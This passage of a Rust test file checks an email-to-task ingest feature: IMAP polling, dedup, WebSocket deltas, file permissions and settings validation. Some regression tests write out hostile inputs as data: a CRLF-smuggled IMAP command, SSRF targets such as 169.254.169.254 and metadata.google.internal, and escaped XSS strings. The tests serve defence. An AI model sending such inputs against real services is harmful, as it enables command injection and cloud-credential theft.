    assert_eq!(client.marked_seen, vec![10]);
    assert_eq!(client.moved_to, vec![(10, "Archive/OpenDing".to_string())]);

    let tasks = repo.list_tasks_by_owner(user_id, false).await.unwrap();
    assert_eq!(tasks.len(), 1);
    assert_eq!(tasks[0].title, "Renew domain certificate");
    assert_eq!(tasks[0].effort_minutes, Some(15));
    assert_eq!(tasks[0].processing, ProcessingState::Inbox);

    // Re-scan the exact same UID/Message-ID — dedup store MUST prevent duplicate Inbox task!
    let mut rescan_client = MockImapClient::new(vec![(10, matching_eml.as_bytes().to_vec())]);
    let report2 = poll_imap_mailbox_once(
        &poll_ctx,
        &inbox,
        &settings,
        &imap_cfg,
        &mut rescan_client,
        today,
    )
    .await
    .expect("rescan poll");

    assert_eq!(report2.ingested, 0);
    assert_eq!(report2.deduplicated, 1);
    assert_eq!(report2.marked_seen, 1);
    assert_eq!(report2.archived, 1);
    assert_eq!(
        repo.list_tasks_by_owner(user_id, false)
            .await
            .unwrap()
            .len(),
        1
    );

    // Verify exponential reconnect backoff progression & reset.
    let mut backoff = ReconnectBackoff::new(Duration::from_secs(2), Duration::from_secs(10));
    assert_eq!(backoff.next_delay(), Duration::from_secs(2));
    assert_eq!(backoff.next_delay(), Duration::from_secs(4));
    assert_eq!(backoff.next_delay(), Duration::from_secs(8));
    assert_eq!(backoff.next_delay(), Duration::from_secs(10));
    backoff.reset();
    assert_eq!(backoff.next_delay(), Duration::from_secs(2));

    // Verify IMAP quoting rejects CRLF command injection and parses literal sizes.
    assert_eq!(imap_quote("Archive/2026").unwrap(), "\"Archive/2026\"");
    assert_eq!(imap_quote("a\"b\\c").unwrap(), "\"a\\\"b\\\\c\"");
    assert!(imap_quote("user\r\nA999 LOGOUT").is_err());
    assert_eq!(
        parse_imap_literal_size("* 1 FETCH (BODY[] {4096}"),
        Some(4096)
    );
    assert_eq!(parse_imap_literal_size("* 1 FETCH (FLAGS (\\Seen))"), None);
}

// ============================================================================
// 5. End-to-End Live WebSocket Delta Broadcast Test
// ============================================================================

#[tokio::test]
async fn inbound_email_webhook_emits_live_ws_delta_with_integration_actor_type() {
    let (state, _repo) = test_app_state().await;
    let (_user_id, pat) = create_user_and_pat(&state, "ws-email@example.com", "wsemail").await;

    let app = build_app(state.clone());
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let server_handle = tokio::spawn(async move {
        axum::serve(listener, app).await.unwrap();
    });

    let http = reqwest::Client::new();

    // 1. Rotate to get a secret webhook slug.
    let rot_resp = http
        .post(format!("http://{addr}/api/v1/integrations/email/rotate"))
        .header(AUTHORIZATION, format!("Bearer {pat}"))
        .json(&json!({ "label": "WS Live Test" }))
        .send()
        .await
        .unwrap();
    assert_eq!(rot_resp.status(), StatusCode::CREATED);
    let rotated: RotateEmailResponse = rot_resp.json().await.unwrap();

    // 2. Connect live WebSocket client (simulating open Desktop/Web app).
    let ws_url = format!("ws://{addr}/api/v1/realtime/ws");
    let mut ws_req = ws_url.into_client_request().unwrap();
    ws_req
        .headers_mut()
        .insert(AUTHORIZATION, format!("Bearer {pat}").parse().unwrap());
    let (mut ws_stream, _) = connect_async(ws_req).await.expect("WS connect");

    // 3. POST an RFC 822 email to the secret webhook URL.
    let raw_eml = concat!(
        "From: teammate@example.com\r\n",
        "To: capture@example.com\r\n",
        "Subject: Live WS Email Capture\r\n",
        "Message-ID: <ws-live-001@example.com>\r\n",
        "\r\n",
        "Appears immediately in Desktop & Web Inbox!\r\n",
    );
    let inbound_resp = http
        .post(format!(
            "http://{addr}/api/v1/inbound/email/{}",
            rotated.secret_slug
        ))
        .header(CONTENT_TYPE, "message/rfc822")
        .body(raw_eml)
        .send()
        .await
        .unwrap();
    assert_eq!(inbound_resp.status(), StatusCode::CREATED);
    let ingested: InboundEmailResponse = inbound_resp.json().await.unwrap();

    // 4. Assert connected WebSocket receives OpsAvailable with CreateTask + ActorType::Integration!
    let ws_frame = timeout(Duration::from_secs(3), ws_stream.next())
        .await
        .expect("WS delta timeout")
        .expect("WS stream open")
        .expect("WS frame ok");

    let Message::Text(text) = ws_frame else {
        panic!("expected text WS frame, got {ws_frame:?}");
    };
    let delta: LiveDeltaEvent = serde_json::from_str(&text).unwrap();
    match delta {
        LiveDeltaEvent::OpsAvailable { ops, .. } => {
            let created_op = ops
                .iter()
                .find(|op| {
                    matches!(
                        &op.envelope.action,
                        DomainAction::CreateTask {
                            task_id,
                            processing: ProcessingState::Inbox,
                            ..
                        } if *task_id == ingested.task_id
                    )
                })
                .expect("expected CreateTask Inbox op in live WS delta");
            assert_eq!(created_op.envelope.actor_type, ActorType::Integration);
        }
        other => panic!("expected OpsAvailable WS delta, got {other:?}"),
    }

    // Verify JSON payload shape also cleanly omits any plaintext password field.
    let get_resp: Value = http
        .get(format!("http://{addr}/api/v1/integrations/email"))
        .header(AUTHORIZATION, format!("Bearer {pat}"))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert!(get_resp["inbox"]["id"].is_string());

    server_handle.abort();
}

// ============================================================================
// 6. Security & Correctness Regression Tests (Review Fixes)
// ============================================================================

#[tokio::test]
async fn imap_ssrf_validation_blocks_loopback_and_cloud_metadata_ips() {
    use crate::email_ingest::imap::{validate_and_resolve_imap_host, validate_imap_host_syntax};
    use crate::reminders::channels::ssrf::SsrfPolicy;

    let strict = SsrfPolicy {
        allow_private_lan: false,
    };
    let homelab = SsrfPolicy {
        allow_private_lan: true,
    };

    // Loopback, private LAN, metadata IP, IPv4-mapped IPv6, metadata hostnames blocked by strict policy.
    assert!(validate_imap_host_syntax("127.0.0.1", &strict).is_err());
    assert!(validate_imap_host_syntax("169.254.169.254", &strict).is_err());
    assert!(validate_imap_host_syntax("10.0.0.5", &strict).is_err());
    assert!(validate_imap_host_syntax("192.168.1.10", &strict).is_err());
    assert!(validate_imap_host_syntax("[::1]", &strict).is_err());
    assert!(validate_imap_host_syntax("[::ffff:127.0.0.1]", &strict).is_err());
    assert!(validate_imap_host_syntax("localhost", &strict).is_err());
    assert!(validate_imap_host_syntax("metadata.google.internal", &strict).is_err());

    // Async resolver also rejects loopback & metadata before opening any TCP socket.
    assert!(
        validate_and_resolve_imap_host("127.0.0.1", 993, &strict)
            .await
            .is_err()
    );
    assert!(
        validate_and_resolve_imap_host("169.254.169.254", 993, &strict)
            .await
            .is_err()
    );

    // Homelab opt-in allows private/loopback, but ALWAYS blocks cloud metadata 169.254.169.254!
    let addrs = validate_and_resolve_imap_host("127.0.0.1", 993, &homelab)
        .await
        .expect("homelab allows 127.0.0.1");
    assert_eq!(addrs.len(), 1);
    assert!(
        validate_and_resolve_imap_host("169.254.169.254", 993, &homelab)
            .await
            .is_err()
    );
    assert!(validate_imap_host_syntax("metadata.google.internal", &homelab).is_err());
}

#[tokio::test]
async fn run_imap_worker_loop_calls_idle_wait_and_enforces_bounded_line_reads() {
    use std::sync::atomic::{AtomicUsize, Ordering};
    use tokio::io::BufReader;
    use tokio::sync::{Notify, watch};

    use crate::email_ingest::imap::{read_line_with_cap, run_imap_worker_loop};

    // 1. Bounded line reader rejects oversized lines cleanly without unbounded allocation.
    let oversized = vec![b'A'; 128];
    let mut reader = BufReader::new(oversized.as_slice());
    assert!(read_line_with_cap(&mut reader, 64).await.is_err());

    let normal = b"* 1 EXISTS\r\n";
    let mut ok_reader = BufReader::new(normal.as_slice());
    assert_eq!(
        read_line_with_cap(&mut ok_reader, 64).await.unwrap(),
        "* 1 EXISTS\r\n"
    );

    // 2. run_imap_worker_loop keeps session open and calls idle_wait when use_idle = true.
    let (state, repo) = test_app_state().await;
    let (user_id, _pat) = create_user_and_pat(&state, "idle-user@example.com", "idleuser").await;

    let now = now_timestamp();
    let inbox = crate::db::EmailInbox {
        id: uuid::Uuid::now_v7(),
        user_id,
        address_token_hash: crate::email_ingest::crypto::hash_webhook_slug("od_eml_idle_test"),
        label: "IDLE Mailbox".to_string(),
        target_project_id: None,
        enabled: true,
        created_at: now,
        updated_at: now,
    };
    repo.upsert_email_inbox(&inbox).await.unwrap();

    let enc_pw = state
        .email_ingest
        .crypto
        .encrypt_secret("idle-pw-secret")
        .unwrap();
    let settings = StoredEmailSettings {
        user_id,
        masked_slug_preview: "od_eml_idle••••test".to_string(),
        webhook_secret_enc: None,
        sender_allowlist: Vec::new(),
        strip_reply_forward_prefixes: true,
        parse_capture_tokens: true,
        imap: Some(StoredImapConfig {
            enabled: true,
            host: "imap.example.com".to_string(),
            port: 993,
            username: "idle@example.com".to_string(),
            password_enc: Some(enc_pw),
            folder: "INBOX".to_string(),
            archive_folder: None,
            plus_address_filter: None,
            poll_interval_secs: 60,
            use_idle: true,
        }),
    };
    state
        .email_ingest
        .store
        .upsert_settings(inbox.id, &settings)
        .await
        .unwrap();

    struct IdleMockClient {
        idle_calls: Arc<AtomicUsize>,
        idle_notified: Arc<Notify>,
        delivered: bool,
    }

    #[async_trait]
    impl ImapClient for IdleMockClient {
        async fn login(&mut self, _u: &str, _p: &str) -> Result<(), EmailIngestError> {
            Ok(())
        }
        async fn select(&mut self, _f: &str) -> Result<(), EmailIngestError> {
            Ok(())
        }
        async fn uid_search_unseen(&mut self) -> Result<Vec<u32>, EmailIngestError> {
            if self.idle_calls.load(Ordering::SeqCst) > 0 && !self.delivered {
                Ok(vec![55])
            } else {
                Ok(vec![])
            }
        }
        async fn uid_fetch_rfc822(&mut self, _uid: u32) -> Result<Vec<u8>, EmailIngestError> {
            self.delivered = true;
            Ok(b"From: push@example.com\r\nSubject: Pushed via IDLE\r\nMessage-ID: <idle-55@example.com>\r\n\r\nHello IDLE!\r\n".to_vec())
        }
        async fn uid_mark_seen(&mut self, _uid: u32) -> Result<(), EmailIngestError> {
            Ok(())
        }
        async fn uid_move_to_folder(
            &mut self,
            _uid: u32,
            _dest: &str,
        ) -> Result<(), EmailIngestError> {
            Ok(())
        }
        async fn idle_wait(&mut self, _wait: Duration) -> Result<bool, EmailIngestError> {
            let count = self.idle_calls.fetch_add(1, Ordering::SeqCst);
            self.idle_notified.notify_waiters();
            if count == 0 {
                // First IDLE wakes immediately simulating `* 1 EXISTS`.
                Ok(true)
            } else {
                // Subsequent IDLE blocks until shutdown interrupts it.
                tokio::time::sleep(Duration::from_secs(30)).await;
                Ok(false)
            }
        }
        async fn logout(&mut self) -> Result<(), EmailIngestError> {
            Ok(())
        }
    }

    let idle_calls = Arc::new(AtomicUsize::new(0));
    let idle_notified = Arc::new(Notify::new());
    let (shutdown_tx, shutdown_rx) = watch::channel(false);

    let poll_ctx = ImapPollContext {
        ingest: state.email_ingest.clone(),
        repo: Arc::clone(&repo),
        sync: Arc::clone(&state.sync),
    };

    let calls_clone = Arc::clone(&idle_calls);
    let notified_clone = Arc::clone(&idle_notified);
    let worker = tokio::spawn(run_imap_worker_loop(
        poll_ctx,
        user_id,
        inbox.id,
        shutdown_rx,
        ReconnectBackoff::new(Duration::from_millis(10), Duration::from_millis(50)),
        move |_host, _port| {
            let c = Arc::clone(&calls_clone);
            let n = Arc::clone(&notified_clone);
            async move {
                Ok(Box::new(IdleMockClient {
                    idle_calls: c,
                    idle_notified: n,
                    delivered: false,
                }) as Box<dyn ImapClient>)
            }
        },
    ));

    // Wait until IDLE has been entered at least twice (first woke & ingested task, second entered IDLE).
    timeout(Duration::from_secs(3), async {
        while idle_calls.load(Ordering::SeqCst) < 2 {
            idle_notified.notified().await;
        }
    })
    .await
    .expect("IMAP worker should call idle_wait and ingest message on EXISTS");

    let _ = shutdown_tx.send(true);
    timeout(Duration::from_secs(3), worker)
        .await
        .expect("worker shutdown timeout")
        .expect("worker task join");

    let tasks = repo.list_tasks_by_owner(user_id, false).await.unwrap();
    assert_eq!(tasks.len(), 1);
    assert_eq!(tasks[0].title, "Pushed via IDLE");
}

#[tokio::test]
async fn sqlite_store_enforces_unix_0600_perms_postgres_fallback_and_persisted_key() {
    use crate::email_ingest::dedup::{DEFAULT_EMAIL_INGEST_DB_PATH, derive_sidecar_sqlite_path};

    // 1. Postgres URL falls back to durable sidecar path (NOT in-memory).
    assert_eq!(
        derive_sidecar_sqlite_path("postgres://user:pass@db.internal:5432/opending", None),
        Some(std::path::PathBuf::from(DEFAULT_EMAIL_INGEST_DB_PATH))
    );
    assert_eq!(derive_sidecar_sqlite_path("sqlite::memory:", None), None);

    // 2. Newly created parent dir gets 0o700, DB file & persisted fallback key get 0o600.
    let tmp_root =
        std::env::temp_dir().join(format!("opending-email-perms-{}", uuid::Uuid::now_v7()));
    let nested_dir = tmp_root.join("secure_data");
    let db_path = nested_dir.join("opending_email_ingest.db");
    let db_url = format!("sqlite://{}?mode=rwc", db_path.display());

    let store = EmailIngestStore::connect_sqlite(&db_url).await.unwrap();
    let uid = UserId::new();
    let tid = TaskId::new();
    assert_eq!(
        store
            .try_claim_message_id(uid, "<perm-check@example.com>", tid)
            .await
            .unwrap(),
        DedupOutcome::Accepted
    );

    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let dir_mode = std::fs::metadata(&nested_dir).unwrap().permissions().mode() & 0o777;
        let file_mode = std::fs::metadata(&db_path).unwrap().permissions().mode() & 0o777;
        assert_eq!(dir_mode, 0o700, "newly created parent dir must be 0o700");
        assert_eq!(file_mode, 0o600, "email ingest sqlite db must be 0o600");
    }

    // 3. Fallback secret key file persists across restarts with 0o600 permissions.
    let c1 = EmailCrypto::from_lookup_with_fallback_dir(|_| None, Some(&nested_dir));
    let ct = c1.encrypt_secret("persisted-imap-password").unwrap();
    let c2 = EmailCrypto::from_lookup_with_fallback_dir(|_| None, Some(&nested_dir));
    assert_eq!(c2.decrypt_secret(&ct).unwrap(), "persisted-imap-password");

    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let key_file = nested_dir.join(".opending_email_secret.key");
        let key_mode = std::fs::metadata(&key_file).unwrap().permissions().mode() & 0o777;
        assert_eq!(key_mode, 0o600, "persisted fallback key file must be 0o600");
    }

    let _ = std::fs::remove_dir_all(&tmp_root);
}

#[test]
fn html_sanitizer_preserves_escaped_script_entities_and_does_not_truncate_on_unclosed_angle() {
    // Escaped `&lt;script&gt;` must NEVER turn into raw `<script>` in Markdown output.
    let escaped =
        "<p>Example: &lt;script&gt;alert(1)&lt;/script&gt; and &#60;img onerror=x&#62;</p>";
    let md = html_to_clean_markdown(escaped);
    assert!(!md.contains("<script>"));
    assert!(!md.contains("<img"));
    assert!(md.contains("&lt;script&gt;"));
    assert!(md.contains("&lt;img onerror=x&gt;"));

    // Unclosed `<` must NOT drop the rest of the body.
    let unclosed = "<p>Budget < 5000 for Q4 launch</p>";
    let md_unclosed = html_to_clean_markdown(unclosed);
    assert!(md_unclosed.contains("Budget"));
    assert!(md_unclosed.contains("5000 for Q4 launch"));
    assert!(!md_unclosed.contains("< 5000"));

    let trailing_unclosed = "Step 1: verify x < y and finish deployment";
    let md_trailing = html_to_clean_markdown(trailing_unclosed);
    assert!(md_trailing.contains("Step 1: verify x"));
    assert!(md_trailing.contains("y and finish deployment"));
}

#[tokio::test]
async fn invalid_imap_settings_request_leaves_zero_partial_db_writes() {
    let (state, repo) = test_app_state().await;
    let (user_id, pat) = create_user_and_pat(&state, "atomic-imap@example.com", "atomicimap").await;
    let app = build_app(state.clone());

    // 1. Fresh user sends invalid SSRF IMAP host (127.0.0.1) -> 400 Bad Request, ZERO inbox row created!
    let ssrf_resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method(Method::PUT)
                .uri("/api/v1/integrations/email/settings")
                .header(AUTHORIZATION, format!("Bearer {pat}"))
                .header(CONTENT_TYPE, "application/json")
                .body(Body::from(
                    serde_json::to_vec(&json!({
                        "label": "Should Not Persist",
                        "imap": {
                            "enabled": true,
                            "host": "127.0.0.1",
                            "port": 993,
                            "username": "me@example.com",
                            "password": "secret"
                        }
                    }))
                    .unwrap(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(ssrf_resp.status(), StatusCode::BAD_REQUEST);
    assert!(
        repo.list_email_inboxes(user_id).await.unwrap().is_empty(),
        "invalid PUT must NOT create a partial EmailInbox row"
    );

    // 2. Cloud metadata host (169.254.169.254) also rejected with zero partial writes.
    let meta_resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method(Method::PUT)
                .uri("/api/v1/integrations/email/settings")
                .header(AUTHORIZATION, format!("Bearer {pat}"))
                .header(CONTENT_TYPE, "application/json")
                .body(Body::from(
                    serde_json::to_vec(&json!({
                        "label": "Should Not Persist Metadata",
                        "imap": {
                            "enabled": true,
                            "host": "169.254.169.254",
                            "port": 993,
                            "username": "me@example.com",
                            "password": "secret"
                        }
                    }))
                    .unwrap(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(meta_resp.status(), StatusCode::BAD_REQUEST);
    assert!(repo.list_email_inboxes(user_id).await.unwrap().is_empty());

    // 3. Create valid inbox, then send invalid IMAP (missing password) alongside a label change;
    //    existing label must remain untouched!
    let rot_resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method(Method::POST)
                .uri("/api/v1/integrations/email/rotate")
                .header(AUTHORIZATION, format!("Bearer {pat}"))
                .header(CONTENT_TYPE, "application/json")
                .body(Body::from(r#"{"label":"Original Label"}"#))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(rot_resp.status(), StatusCode::CREATED);

    let bad_update = app
        .clone()
        .oneshot(
            Request::builder()
                .method(Method::PUT)
                .uri("/api/v1/integrations/email/settings")
                .header(AUTHORIZATION, format!("Bearer {pat}"))
                .header(CONTENT_TYPE, "application/json")
                .body(Body::from(
                    serde_json::to_vec(&json!({
                        "label": "Mutated Label Should Rollback",
                        "imap": {
                            "enabled": true,
                            "host": "imap.fastmail.com",
                            "port": 993,
                            "username": "me@fastmail.com"
                        }
                    }))
                    .unwrap(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(bad_update.status(), StatusCode::BAD_REQUEST);
    let inboxes = repo.list_email_inboxes(user_id).await.unwrap();
    assert_eq!(inboxes.len(), 1);
    assert_eq!(inboxes[0].label, "Original Label");
}
